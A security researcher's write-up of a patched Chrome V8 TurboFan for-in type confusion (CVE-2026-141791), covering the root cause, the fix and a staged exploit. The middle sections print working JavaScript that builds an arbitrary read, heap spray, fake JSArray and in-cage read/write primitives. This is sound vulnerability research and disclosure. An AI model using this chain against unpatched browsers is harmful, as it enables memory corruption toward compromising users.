---
title: "TurboFan for-in receiver identity type confusion (CVE-2026-141791)"
date: "2026-12-09"
description: "TurboFan's fast for-in path applied a Number wrapper's enum cache to a primitive number, turning a property load into a read from an attacker-chosen address inside the V8 heap cage. Root cause, exploit primitive, and fix."
tags: [Chrome, V8]
categories: [Findings]
draft: true
---

> LLM helped me draft this post, and I rewrote it to sound like me. Go easy on anything that still reads strange.

I found this bug on my own before the fix landed and built the exploit chain below. Chrome fixed it as [CVE-2026-141791](https://chromereleases.googleblog.com/2026/12/stable-channel-update-for-desktop.html), a high-severity type confusion in V8, in 158.0.8127.107 on December 1, 2026; the report credit in the release notes goes to OpenAI Codex Security (amyb), who filed it on 2026-11-13. The fix landed in V8 on November 25 as [commit b2343687a395](https://chromium.googlesource.com/v8/v8/+/b2343687a3959b509bffdf462b9bb071d60f54f2) (CL 8856283) and was backported to the M156, M158, and M159 branches.

The defect is in TurboFan's optimization for the most common for-in loop body, `obj[k]`. To find the object being enumerated, the compiler looks through a `JSToObject` node, and the pre-fix code did so without asking whether the value behind the node was an object or a primitive. For a primitive, `ToObject` has allocated a separate wrapper object that can carry its own properties, and the enum cache indices the compiler applies to the load describe that wrapper. Applied to the primitive itself, the same load computes its address from the primitive's value, which the attacker controls.

The confused load turns out to be a read from an address chosen anywhere in the 4 GiB pointer-compression cage. I used it to build arbitrary 8-byte read and write inside the cage on a release build of Chrome, with no V8 flags, no native syntax, and no user interaction.

## Background: the fast for-in path in V8

A `for-in` loop starts by collecting the enumerable property names of its subject. When the subject's map allows it, V8 keeps the names in a cache attached to the map's descriptor array, next to a parallel array of field indices. This is the enum cache, and ["Fast for-in in V8"](https://v8.dev/blog/fast-for-in) describes it. `ForInPrepare` returns the subject's map (called `cache_type` in the compiler), the array of keys, and their count; the field indices live beside the keys in the enum cache, and optimized code reaches them through `cache_type`. Each iteration, `ForInNext` hands out the next key, and the runtime compares the subject's current map against `cache_type` to detect changes made during the loop.

In fast mode, TurboFan optimizes the common loop body `obj[k]` as well. The key `k` is known to name an own enumerable property of `obj`, and the enum cache holds the property's field index, so `JSNativeContextSpecialization::ReduceJSLoadPropertyWithEnumeratedKey` rewrites `obj[k]` into a `LoadFieldByIndex(obj, enum_indices[i])`, guarded by a map check of `obj` against `cache_type`. Benedikt Meurer described the optimization in ["Restoring for..in peak performance"](https://benediktmeurer.de/2017/09/07/restoring-for-in-peak-performance/).

`LoadFieldByIndex` performs no checks of its own; the compiler emits it only after establishing the receiver's map, and it trusts that. Its index argument is an encoded value computed by `FieldIndex::GetLoadByFieldIndex`: an in-object property gets a non-negative index, and an out-of-object property with raw index `i` gets `-(i + 1)`. Either value is shifted left by one bit, and the low bit then marks a mutable double field. The first property stored in an object's properties backing store has the encoded index `-2`.

## Background: ToObject and primitives

ECMA-262 defines for-in over an enumeration object produced by [ToObject](https://tc39.es/ecma262/#sec-toobject): [the loop evaluates `ToObject(expr)` once](https://tc39.es/ecma262/#sec-for-in-and-for-of-statements) and iterates over the result's enumerable properties. `ToObject` returns its argument unchanged when that is already an object. For a primitive, it allocates a new wrapper object of the matching type, a `Number` object for a number.

The wrapper allocation happens again inside the loop body. The expression `n[k]` is a [member expression evaluation](https://tc39.es/ecma262/#sec-member-expression-runtime-semantics-evaluation), which calls `ToObject` on `n` again, so every property read on a primitive gets a fresh wrapper. The enumeration object from the head of the loop and the wrappers created by property reads are different objects even though they wrap the same primitive. The specification never hands the for-in wrapper to script code, but `Object(n)` creates the same kind of object explicitly, and that object is a first-class object that can be given properties.

With an explicit wrapper as the enumeration object, the specification requires:

```js
const n = Number(input);   // primitive number
const w = Object(n);       // a NEW Number wrapper each time
w.own = 42;

for (const k in w) {
  // w[k] sees the wrapper's own property:
  w[k]              // => 42
  // n[k] performs ToObject(n) on the primitive: a different,
  // property-less wrapper:
  n[k]              // => undefined
  Object.prototype.hasOwnProperty.call(n, k)  // => false
}
```

The wrapper `w` has an own enumerable property `"own"`, so the loop visits it. The primitive `n` has no properties at all. Property reads on `n` convert it to a new wrapper that does not have `"own"`, so `n[k]` is `undefined` and the own-property check on `n` is `false`. Nothing in this code changes the wrapper or its prototype chain during the loop, so the results follow from the specification, and an engine that returns `42` for `n[k]` here is wrong.

## Root cause

The bytecode generator emits a `ToObject` bytecode for the for-in subject, and the bytecode graph builder turns it into a `JSToObject` node. `JSForInNext` takes that node as its receiver, while a `JSLoadProperty` for `n[k]` inside the loop takes `n` directly. The reducer in `ReduceJSLoadPropertyWithEnumeratedKey` has to decide whether the load's receiver is the object being enumerated, and the pre-fix code explained its choice in a comment:

```cpp
// Also note that it's safe to look through the {JSToObject}, since the
// [[Get]] operation does an implicit ToObject anyway, and these operations
// are not observable.
```

The code did exactly that:

```cpp
// js-native-context-specialization.cc, before the fix
Node* object = name.receiver();             // the JSForInNext receiver
...
if (object->opcode() == IrOpcode::kJSToObject) {
  object = NodeProperties::GetValueInput(object, 0);   // unconditional unwrap
}
bool speculating_object_is_receiver = false;
if (object != receiver) {
  // speculative path: requires uninitialized load feedback, then adds
  // CheckHeapObject(receiver) and always emits the map check
}
// The map check against cache_type is only emitted when observable side
// effects sit between the for-in and the load, or when speculating.
if (!NodeProperties::NoObservableSideEffectBetween(effect, name) ||
    speculating_object_is_receiver) {
  // CheckIf(receiver_map == cache_type)
}
Node* value = effect = graph()->NewNode(simplified()->LoadFieldByIndex(),
                                        receiver, key, effect, control);
```

The comment's reasoning holds when the subject is already a JSReceiver. `ToObject` returns it unchanged, so the two receivers are the same object, and looking through the node is sound. It fails for a primitive. The implicit `ToObject` inside `[[Get]]` allocates a new wrapper each time, and an explicit `Object(n)` wrapper may have escaped with its own properties.

In the trigger, two reductions shape the graph before the load is processed. `JSCallReducer::ReduceObjectConstructor` rewrites the call `Object(n)` into a `JSToObject(n)` node. Then `JSNativeContextSpecialization::ReduceJSToObject` removes the `ToObject` the for-in statement applied to `w`, because by then the store `w.own = 42` has left a `CheckMaps(w)` against the wrapper's map on the effect chain, so `w` is statically known to be a JSReceiver. What remains is a `JSForInNext` whose receiver is a `JSToObject` of the load's own receiver, which is the shape the look-through was written for. The difference is that this `JSToObject` is the explicit `Object(n)` call: its result has escaped into script code and carries an enum cache of its own. `JSForInPrepare` recorded `w`'s map as `cache_type` and `w`'s field index for `"own"` in the enum cache.

Two things go wrong:

1. The unconditional unwrap replaces `object` with `n`, which is the load's receiver, so the code takes the trusted path. No `CheckHeapObject`, no receiver-type guard, nothing that would ever deoptimize on a Smi or a `HeapNumber`.
2. The defensive map check against `cache_type` is only emitted when observable side effects sit between the for-in and the load. In the minimal trigger, `for (const k in w) return n[k];`, there are none, so no map check reaches the final code either.

What executes is `LoadFieldByIndex(receiver = n, key)` with `key` being the wrapper's field index for `"own"`, which is `-2`, on a value that is either a Smi or a `HeapNumber`.

The speculative path that the bug bypasses was doing the right thing. When `object != receiver`, the reducer requires uninitialized load feedback, inserts a `CheckHeapObject` on the receiver, and always emits the map check against `cache_type`. For a Smi receiver the `CheckHeapObject` deoptimizes; for a `HeapNumber` the map check does, since `cache_type` is the wrapper's map. The guards were all present; the unwrap skipped them.

`JSCallReducer::ReduceObjectPrototypeHasOwnProperty` has the same consumer of the enum cache for `Object.prototype.hasOwnProperty.call(obj, k)` and had the same unconditional unwrap. That variant does not crash. It answers `true` from the enum cache for a property the primitive cannot have, which makes it a crash-free detector for the defect.

## From the confusion to an attacker-chosen address

The upstream regression test, [regress-585624823.js](https://chromium.googlesource.com/v8/v8/+/refs/heads/main/test/mjsunit/compiler/regress-585624823.js), covers four shapes. The minimal one:

```js
function readField(x) {
  const n = Number(x);
  const w = Object(n);
  w.own = 42;
  for (const k in w) return n[k];
}
```

On an affected build this returns the raw result of the confused load instead of `undefined`. With a Smi receiver the load dereferences a low address. For an input of `7` the tagged Smi is `0xe`, and reading "offset 4" through a tagged base gives address `0x11`, which is the fault observed. With a `HeapNumber` receiver the fault address tracks the input's bit pattern (`1.1` produced a fault address ending in `999999a1`). DCHECK, release, and ASAN builds all crash on this direct read, while the `hasOwnProperty` variant returns wrong results without crashing. The defect belongs to classic TurboFan: `--jitless`, Sparkplug, and Maglev all pass the controls, and the wrong result appears exactly when `V8.TFBytecodeGraphBuilder` is in the compilation pipeline.

### Why the receiver's bits become an address

A Number wrapper has no in-object property slots, so its first added property lands in the properties backing store at raw index 0. `GetLoadByFieldIndex` encodes that as `-2`.

The Turboshaft lowering of `LoadFieldByIndex` in [machine-lowering-reducer-inl.h](https://chromium.googlesource.com/v8/v8/+/refs/heads/main/src/compiler/turboshaft/machine-lowering-reducer-inl.h) handles a negative index by loading the receiver's `properties_or_hash` field first:

```cpp
IF (__ IntPtrLessThan(index, 0)) {
  // The field is located in the properties backing store of {object}.
  V<Object> properties = __ template LoadField<Object>(
      object, AccessBuilder::ForJSObjectPropertiesOrHashKnownPointer());
  V<WordPtr> out_of_object_index = __ WordPtrSub(0, index);
  V<Object> result =
      __ Load(properties, out_of_object_index,
             LoadOp::Kind::Aligned(BaseTaggedness::kTaggedBase),
             MemoryRepresentation::AnyTagged(),
             OFFSET_OF_DATA_START(FixedArray) - kTaggedSize,
             kTaggedSizeLog2 - 1);
```

The receiver here is a `HeapNumber`. Under [pointer compression](https://v8.dev/blog/pointer-compression) a `HeapNumber` is a 4-byte map followed by the 8-byte double, so the 4 bytes that the lowering reads as `properties_or_hash`, at offset 4, are the low 32 bits of the double payload. `ForJSObjectPropertiesOrHashKnownPointer` skips the Smi check and decompresses the word with the cage base, so the backing-store base becomes `cage_base + low32(double_bits)`. The element load adds `OFFSET_OF_DATA_START(FixedArray)` (8 bytes), drops the heap-object tag (1), and the scaled index for raw property 0 adds nothing:

```text
read_address = cage_base + low32(double_bits) + 7
```

The attacker picks the double's bit pattern, so this is a read of a tagged word from nearly any offset inside the 4 GiB cage.

The high 32 bits of the double are held at `0x3ff00000`, which keeps the value a finite number close to 1.0 while the low 32 bits are free to choose. An integral value would be canonicalized to a Smi and would never allocate a `HeapNumber`, so the low word is never left at zero.

```js
const bitBuffer = new ArrayBuffer(8);
const bitView = new DataView(bitBuffer);
function numberFromWords(lo, hi) {
  bitView.setUint32(0, lo, true);
  bitView.setUint32(4, hi, true);
  return bitView.getFloat64(0, true);
}
function readSmi(value) {
  const number = Number(value);
  const wrapper = Object(number);
  wrapper.own = 42;
  for (const key in wrapper) return number[key];
}
function readAt(cageOffset) {
  const low = (cageOffset - 7) >>> 0;
  return readSmi(numberFromWords(low, 0x3ff00000));
}
```

`readAt(x)` returns the tagged word at `cage_base + x`. An even word decodes as a Smi and comes back as a plain number, which is why the reader is named `readSmi`. An odd word decodes as a compressed pointer and comes back as a live reference to whatever sits at that address.

The second case needs care. The reference is materialized without any check that the address holds a well-formed object. Calling `typeof` on a value that is really a `FixedDoubleArray` reaches `UNREACHABLE` (SIGILL), and a materialized pointer into the middle of an object that survives a stack scan faults the conservative garbage collector. In the chain below, materialized values are only compared by identity.

## Verifying the primitive

Read-only space sits at the start of the cage, and its layout is fixed for a given build, so a few known values serve as a test pattern. The `kind` field of an `Oddball` is a Smi, and [oddball.h](https://chromium.googlesource.com/v8/v8/+/refs/heads/main/src/objects/oddball.h) fixes the constants: `false` is 0, `true` is 1, `null` is 3, and `undefined` is 4. Reading the four `kind` fields through the primitive on a build with classic TurboFan forced produced:

| HeapNumber bits | low32 | Target offset (low32 + 7) | Correct result | Classic TurboFan returns |
| --- | ---: | ---: | --- | ---: |
| `3ff0000000000021` | `0x21` | `0x28` | `undefined` | `4` |
| `3ff000000000003d` | `0x3d` | `0x44` | `undefined` | `3` |
| `3ff0000000000065` | `0x65` | `0x6c` | `undefined` | `0` |
| `3ff0000000000081` | `0x81` | `0x88` | `undefined` | `1` |

Every optimized call returned the kind of the oddball at the chosen offset instead of `undefined`. The unoptimized build and the forced-Sparkplug and forced-Maglev builds returned the correct value, and standalone `d8` under natural tier-up, with no flags, gives the same numbers. Natural tier-up needs about 160,000 calls before the optimized code is in place.

## Turning the read into in-cage read/write

An attacker-chosen read is a strong primitive, and the usual way to exploit one in V8 is to find an address whose contents you control, plant a fake object there, and obtain a reference to it. This primitive does the last step by itself, since an odd word comes back as a live object. The chain below turns it into arbitrary in-cage read and write; I ran it on Chrome for Testing 158.0.8127.88, a build from before the fix, with the sandbox enabled and no V8 flags. It has five stages.

### Stage 1: arming the primitive

The reader needs the wrapper's transition map and enum cache to exist before it is first compiled, so the chain warms them up, then calls the reader in a loop until TurboFan has replaced it:

```js
{
  const warm = Object(0);        // pre-create transition map + enum cache
  warm.own = 42;                 // so the first optimized call sees fast feedback
  for (const key in warm) void key;
}
const ARM_ITERS = 160000;
const armValue = numberFromWords(0x21, 0x3ff00000);
for (let i = 0; i < ARM_ITERS; ++i) {
  const r = readSmi(armValue);   // tier-up converges; the wrong value proves
                                 // the optimized path is installed
}
```

The primitive deoptimizes and re-optimizes as it is used, so every group of reads is preceded by a re-arm guard, `readAt(0x28) === 4`, which is the `undefined` kind from the table above. When the guard fails, the loop re-arms before continuing.

### Stage 2: spraying objects that never move

```js
const COPIES = 8;
const sprayArrays = [];
const filler = numberFromWords(0x22222220, 0x33333330);
for (let c = 0; c < COPIES; ++c) {
  const arr = new Array(0x8000);
  for (let i = 0; i < 0x8000; ++i) arr[i] = filler;
  arr[0x100] = numberFromWords(M0_LO, M0_HI);
  arr[0x101] = numberFromWords(M1_LO, M1_HI);
  arr[0x102] = numberFromWords(M2_LO, M2_HI);
  sprayArrays.push(arr);
}
```

A `new Array(0x8000)` filled with doubles has a `FixedDoubleArray` elements store of 256 KB plus an 8-byte header. The large-object allocator places it on a fresh page, and it never moves afterwards, so addresses found by scanning stay valid across the garbage collections the chain triggers. Slots `0x100` to `0x102` hold marker doubles whose bit patterns are chosen to read back as distinct Smis.

### Stage 3: locating the spray

The first fresh page drifts by a few pages between runs, in multiples of `0x40000`, so eight copies are sprayed and the scan walks candidate page bases looking for the marker:

```js
const M1_LO = 0x2468ace4, M1_HI = 0x13572468;
const cand = PAGE + k * 0x40000;
const m0 = readAt(cand + 0x818);
if (m0 === M0_LO / 2) {
  const m1 = readAt(cand + 0x81c);
  const m2 = readAt(cand + 0x820);
  // m1 === M0_HI / 2 && m2 === M1_LO / 2 identifies slot 0x100 of the elements
}
```

The copy that owns the found page is identified by probing: the chain writes a sentinel into one array at a time and reads it back through the primitive.

### Stage 4: planting a fake array

Three pointers have to be known: the map of a packed-double `JSArray`, the `FixedDoubleArray` map, and `empty_fixed_array`, which serves as the fake array's properties pointer. I read them out of a `%DebugPrint` log once and then used them as constants; the addresses are stable across runs of the same build.

```js
const fakeObjAddr  = elementsData + 0x200 * 8;
const ptrWordAddr  = elementsData + 0x300 * 8;
const FAKE_LEN_SMI = 0x2000 * 2;
const selfTarget   = elementsData + 0x400 * 8;
// GC safety: the fake array's elements must look like a real
// FixedDoubleArray (map + Smi length) to a conservative GC scan.
const FD_HEADER_HI = 0x8000 * 2;                  // Smi(0x8000): capacity >= length
sprayCopy[0x3ff] = numberFromWords(CALIB.fdMapPtr, FD_HEADER_HI);  // fake elements header: map | length
sprayCopy[0x200] = numberFromWords(fakeMap, propertiesPtr);   // map | properties
sprayCopy[0x201] = numberFromWords((selfTarget - 7) >>> 0,    // elements | length
                                   FAKE_LEN_SMI);
sprayCopy[0x300] = numberFromWords((fakeObjAddr + 1) >>> 0, M2_HI);  // tagged pointer
...
const fakeArr = readAt(ptrWordAddr);   // odd word -> live JSArray reference
```

The geometry works out as follows. Each element of the spray is a double, so slot `i` of `sprayCopy` is the 8 bytes at `elementsData + 8 * i`, and each half of the double is one compressed 32-bit tagged word. The double at slot `0x200` and the one at `0x201` together form the header of a fake `JSArray` at `fakeObjAddr`: its map and properties pointer in the first double, its elements pointer and length in the second. The elements pointer, `selfTarget - 7`, is the tagged address of a `FixedDoubleArray` whose header occupies slot `0x3ff` (its low word is the `FixedDoubleArray` map and its high word a Smi length of `0x8000`) and whose data therefore begins at `selfTarget`, slot `0x400`. The low word of the double at slot `0x300` is the fake array's own tagged pointer. Reading `ptrWordAddr` through the primitive returns that odd word, and `LoadFieldByIndex` materializes it as a live `JSArray` whose element window overlaps the real spray array.

The header in slot `0x3ff` is there for the garbage collector. `fakeArr` is a root for as long as it is live, and a collection follows its elements pointer, so the fake elements store has to present a valid map and a capacity no smaller than the array's length.

### Stage 5: arbitrary in-cage read and write

```js
const ld = new Function("a", "i", "return a[i];");
const st = new Function("a", "i", "v", "a[i] = v;");
const readBack = ld(fakeArr, 0);        // the spray[0x400] slot
st(fakeArr, 0, 13.37);
const seen = ld(sprayCopy, 0x400);      // read back through the real array

sprayCopy[0x201] = numberFromWords((altTarget - 7) >>> 0, FAKE_LEN_SMI);
st(fakeArr, 0, 1234.5);                 // now lands at altTarget
```

The fake array's element 0 is the double at `selfTarget`, which is also the real array's slot `0x400`, so a write through one is visible through the other. Rewriting the double at slot `0x201`, the fake array's `elements` word, moves the window, and any address in the cage becomes an 8-byte read or write this way.

Three details made the chain stable:

1. Every access runs through a freshly created interpreted function, so the optimizing outer function can neither eliminate the repeated reads of the fake array nor fold the writes.
2. The fake elements capacity (`Smi(0x8000)`) must be at least the fake array's length (`Smi(0x2000)`). Otherwise the store path grows or normalizes the elements, and the write lands in a real array instead.
3. Sentinel comparisons avoid values that would read back as negative 31-bit Smis; `0x0c0deb0e` was used.

### Where the sandbox stops it

With the fake array, I could also reach the fields of a large `Uint8Array`. Its `external_pointer` field is a sandboxed pointer stored as an offset shifted left by 24 bits, at object offset `0x30`. Adding `0x08000000` to the low word moves the typed array's data window by exactly 8 bytes inside the sandbox, so `ta[0..7]` then returns the bytes that were at `ta[8..15]`. The access is still inside the sandbox.

A dump of a real `Uint8Array` and its `ArrayBuffer` through the fake array shows why the primitive ends here. `byte_length`, `length`, the external pointer, and the extension are each stored as a bounded size, a handle, or an index; none of them is a raw 64-bit pointer. The [V8 sandbox](https://v8.dev/blog/sandbox) is enabled in the release binary, and an in-cage read or write cannot cross it by design. Crossing it would take a separate sandbox-escape bug, which this chain does not include.

## The fix

The fix encodes the distinction between the two kinds of `ToObject` in the graph. `JSToObject` gains a `ToObjectMode` parameter:

```cpp
// Distinguishes explicit ToObject conversions (e.g. Object(x), where a boxed
// primitive wrapper can escape and acquire own properties) from implicit
// Bytecode::kToObject conversions emitted for for..in / with statements.
enum class ToObjectMode : uint8_t {
  kExplicit,
  kForInOrWith,
};
```

`BytecodeGraphBuilder::VisitToObject`, which handles the `ToObject` bytecode that the generator emits for for-in and `with` statements, is now the only producer of `kForInOrWith`. Both reducers unwrap a `JSToObject` only in two cases:

```cpp
bool check_receiver = false;
if (object->opcode() == IrOpcode::kJSToObject &&
    NodeProperties::GetValueInput(object, 0) == receiver) {
  if (!NodeProperties::CanBePrimitive(broker(), receiver, Effect{effect})) {
    object = receiver;                    // proven JSReceiver: safe to unwrap
  } else if (ToObjectModeOf(object->op()) == ToObjectMode::kForInOrWith) {
    object = receiver;                    // implicit for-in conversion only
    check_receiver = true;
  }
}
if (object == receiver) {
  if (check_receiver) {
    receiver = effect = graph()->NewNode(simplified()->CheckReceiver(),
                                         receiver, effect, control);
  }
}
```

Unwrapping now needs two things. The `JSToObject` must wrap the load's own receiver, and either the receiver is provably a JSReceiver (`CanBePrimitive` is false) or the node is the implicit for-in conversion. An explicit `Object(n)` carries `kExplicit`, so neither branch applies to it and the load keeps the wrapper as a separate object; it then either takes the speculative path, with its `CheckHeapObject` and map check, or stays a regular property load. The implicit conversion that the bytecode generator inserts is still looked through, since the wrapper it allocates is unobservable, but only behind a `CheckReceiver` that deoptimizes on a primitive. The commit message states the restored invariant: "Looking through JSToObject(receiver) in JSForInNext is only valid when the receiver is a JSReceiver; for primitives, JSToObject allocates a distinct wrapper that may carry its own enumerable properties."

Both consumers shared the unwrap, and the same commit changed both. The regression test covers a load from the primitive that is optimized directly, the same load behind a branch so that its feedback is uninitialized at optimization time, `hasOwnProperty` on the primitive, and a load from the wrapper that must keep returning `42`. Because the change is in the compiler, every build that runs classic TurboFan gets it.

## References

- [CVE-2026-141791](https://www.cve.org/CVERecord?id=CVE-2026-141791) and the [Chrome 158.0.8127.107 release notes](https://chromereleases.googleblog.com/2026/12/stable-channel-update-for-desktop.html)
- [Chromium issue 585624823](https://issues.chromium.org/issues/585624823)
- The fix: [CL 8856283](https://chromium-review.googlesource.com/c/v8/v8/+/8856283), [commit b2343687a395](https://chromium.googlesource.com/v8/v8/+/b2343687a3959b509bffdf462b9bb071d60f54f2), and the regression test [regress-585624823.js](https://chromium.googlesource.com/v8/v8/+/refs/heads/main/test/mjsunit/compiler/regress-585624823.js)
- [`ReduceJSLoadPropertyWithEnumeratedKey` before the fix](https://chromium.googlesource.com/v8/v8/+/b2343687a3959b509bffdf462b9bb071d60f54f2%5E/src/compiler/js-native-context-specialization.cc), and [`ReduceObjectConstructor` in js-call-reducer.cc](https://chromium.googlesource.com/v8/v8/+/refs/heads/main/src/compiler/js-call-reducer.cc), which turns `Object(n)` into `JSToObject(n)`
- The Turboshaft [lowering of `LoadFieldByIndex`](https://chromium.googlesource.com/v8/v8/+/refs/heads/main/src/compiler/turboshaft/machine-lowering-reducer-inl.h) and [`FieldIndex::GetLoadByFieldIndex`](https://chromium.googlesource.com/v8/v8/+/refs/heads/main/src/objects/field-index-inl.h)
- ["Fast for-in in V8"](https://v8.dev/blog/fast-for-in) and Benedikt Meurer's ["Restoring for..in peak performance"](https://benediktmeurer.de/2017/09/07/restoring-for-in-peak-performance/) on the enum cache and its optimization
- ["Pointer Compression in V8"](https://v8.dev/blog/pointer-compression) for the heap layout that turns the double's low word into an address
- ["The V8 Sandbox"](https://v8.dev/blog/sandbox) on what an in-cage read/write primitive can and cannot reach
- ["Land ahoy: leaving the Sea of Nodes"](https://v8.dev/blog/leaving-the-sea-of-nodes) on Turboshaft, the IR in which `LoadFieldByIndex` is lowered
- ECMA-262: [ToObject](https://tc39.es/ecma262/#sec-toobject), [for-in and for-of statements](https://tc39.es/ecma262/#sec-for-in-and-for-of-statements), and [member expression evaluation](https://tc39.es/ecma262/#sec-member-expression-runtime-semantics-evaluation)
